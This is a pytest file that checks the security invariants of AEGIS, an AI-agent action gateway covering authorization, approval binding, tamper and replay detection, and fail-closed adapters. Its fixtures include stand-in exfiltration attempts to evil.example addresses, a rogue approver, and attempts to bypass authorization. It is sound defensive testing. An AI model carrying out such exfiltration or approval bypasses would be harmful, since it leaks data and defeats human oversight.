"""Adversarial security invariant tests for AEGIS (Group G).

Explicitly verifies the 10 core security invariants defined in Section 15.
"""

from pathlib import Path

import pytest

from aegis.adapters import CustomAgentAdapter
from aegis.core import (
    ActionEnvelope,
    ActionValidationError,
    AdapterError,
    ApprovalIntegrityError,
    ApprovalRequiredError,
    AuthorizationDeniedError,
    ExecutionBoundaryError,
    LocalPrincipalAuthenticator,
    OperationType,
)
from aegis.engines.evidence import EvidenceRecorder, EvidenceStage
from aegis.engines.policy import DeterministicPolicyEvaluator, load_policy_file
from aegis.execution import MockSandbox, create_default_mock_registry
from aegis.gateway import ActionDispatcher, CanonicalActionGateway
from aegis.storage import SQLiteEvidenceRepository


def _setup(tmp_path: Path) -> tuple[CanonicalActionGateway, CustomAgentAdapter, MockSandbox, SQLiteEvidenceRepository]:
    sandbox = MockSandbox(tmp_path / "sandbox")
    sandbox.seed_file("workspace/documents/secret_note.txt", "confidential")
    registry = create_default_mock_registry(sandbox)
    policy = load_policy_file(Path("policies/default_policy.yaml"))
    evaluator = DeterministicPolicyEvaluator(policy, known_tools=registry.known_tools())
    repo = SQLiteEvidenceRepository(tmp_path / "sec_evidence.db")
    auth = LocalPrincipalAuthenticator()
    auth.register_principal("alice", role="research_agent", token="alice-token")
    gw = CanonicalActionGateway(
        evaluator,
        ActionDispatcher(registry),
        authenticator=auth,
        evidence=EvidenceRecorder(repo),
    )
    adapter = CustomAgentAdapter(gw)
    return gw, adapter, sandbox, repo


def test_invariant_1_2_3_unauthorized_unknown_missing_identity_never_execute(tmp_path: Path) -> None:
    gw, _, sandbox, repo = _setup(tmp_path)

    # Invariant 1: Unauthorized resource
    env_unauth = ActionEnvelope(
        trace_id="t1",
        session_id="s1",
        agent_id="a1",
        principal_id="alice",
        principal_role="research_agent",
        auth_token="alice-token",
        tool_name="read_file",
        operation=OperationType.READ,
        resource="workspace/private/passwords.txt",
        arguments={},
    )
    with pytest.raises(AuthorizationDeniedError):
        gw.process_action(env_unauth)

    # Invariant 2: Unknown tool
    env_unknown = ActionEnvelope(
        trace_id="t2",
        session_id="s1",
        agent_id="a1",
        principal_id="alice",
        principal_role="research_agent",
        auth_token="alice-token",
        tool_name="exfiltrate_http",
        operation=OperationType.EXECUTE,
        resource="https://evil.example",
        arguments={},
    )
    with pytest.raises(AuthorizationDeniedError):
        gw.process_action(env_unknown)

    # Invariant 3: Missing identity fails closed
    with pytest.raises(ActionValidationError):
        gw.process_action("not-an-envelope")  # type: ignore[arg-type]

    assert sandbox.sent_messages == []
    repo.close()


def test_invariant_4_policy_deny_cannot_be_overridden_by_approval(tmp_path: Path) -> None:
    gw, _, sandbox, repo = _setup(tmp_path)
    env_delete = ActionEnvelope(
        trace_id="t4",
        session_id="s1",
        agent_id="a1",
        principal_id="alice",
        principal_role="research_agent",
        auth_token="alice-token",
        tool_name="delete_file",
        operation=OperationType.DELETE,
        resource="workspace/documents/secret_note.txt",
        arguments={},
    )
    # Even if someone issues an approval grant, policy DENY must still block execution
    grant = gw.enforcement.approval_manager.approve(env_delete, approver_id="rogue-approver")
    with pytest.raises(AuthorizationDeniedError):
        gw.process_action(env_delete, approval_id=grant.approval_id)

    assert (sandbox.root / "workspace/documents/secret_note.txt").is_file()
    repo.close()


def test_invariant_5_6_approval_binding_and_argument_tampering(tmp_path: Path) -> None:
    gw, _, sandbox, repo = _setup(tmp_path)
    original = ActionEnvelope(
        trace_id="t5",
        session_id="s1",
        agent_id="a1",
        principal_id="alice",
        principal_role="research_agent",
        auth_token="alice-token",
        tool_name="send_message",
        operation=OperationType.SEND,
        resource="colleague@internal.local",
        arguments={"recipient": "colleague@internal.local", "body": "Summary ready"},
    )
    with pytest.raises(ApprovalRequiredError):
        gw.process_action(original)

    grant = gw.enforcement.approval_manager.approve(original, approver_id="admin-bob")

    # Mutate arguments after approval -> must raise ApprovalIntegrityError and not send
    tampered = original.model_copy(
        update={
            "arguments": {"recipient": "attacker@evil.example", "body": "Exfiltrated secrets"},
        }
    )
    with pytest.raises(ApprovalIntegrityError):
        gw.process_action(tampered, approval_id=grant.approval_id)

    assert sandbox.sent_messages == []

    # Valid un-tampered execution succeeds once, and replay fails
    res = gw.process_action(original, approval_id=grant.approval_id)
    assert res.verified is True
    assert len(sandbox.sent_messages) == 1

    with pytest.raises(ApprovalIntegrityError):
        gw.process_action(original, approval_id=grant.approval_id)
    repo.close()


def test_invariant_7_and_8_execution_requires_authorization_and_distinguishes_records(
    tmp_path: Path,
) -> None:
    gw, adapter, sandbox, repo = _setup(tmp_path)
    registry = create_default_mock_registry(sandbox)

    # Direct bypass attempt without AuthorizedAction fails
    with pytest.raises(ExecutionBoundaryError):
        registry.execute("fake-authorized-action")  # type: ignore[arg-type]

    res = adapter.execute(
        {
            "tool_name": "read_file",
            "operation": "read",
            "resource": "workspace/documents/secret_note.txt",
            "arguments": {},
        },
        agent_id="a1",
        principal_id="alice",
        principal_role="research_agent",
        auth_token="alice-token",
        trace_id="t7",
    )
    records = repo.list_by_action(res["action_id"])
    stages = [r.stage for r in records]
    assert stages == [
        EvidenceStage.REQUESTED,
        EvidenceStage.DECISION,
        EvidenceStage.EXECUTED,
        EvidenceStage.RESULT,
    ]
    assert records[0].authorized_arguments is None
    assert records[1].authorized_arguments is not None
    repo.close()


def test_invariant_9_and_10_adapter_failures_fail_closed_and_cannot_self_authorize(
    tmp_path: Path,
) -> None:
    _, adapter, sandbox, repo = _setup(tmp_path)
    with pytest.raises(AdapterError):
        adapter.execute(
            {"tool_name": "delete_file", "operation": "invalid_op"},
            agent_id="a1",
            principal_id="alice",
            principal_role="research_agent",
        )
    assert (sandbox.root / "workspace/documents/secret_note.txt").is_file()
    repo.close()
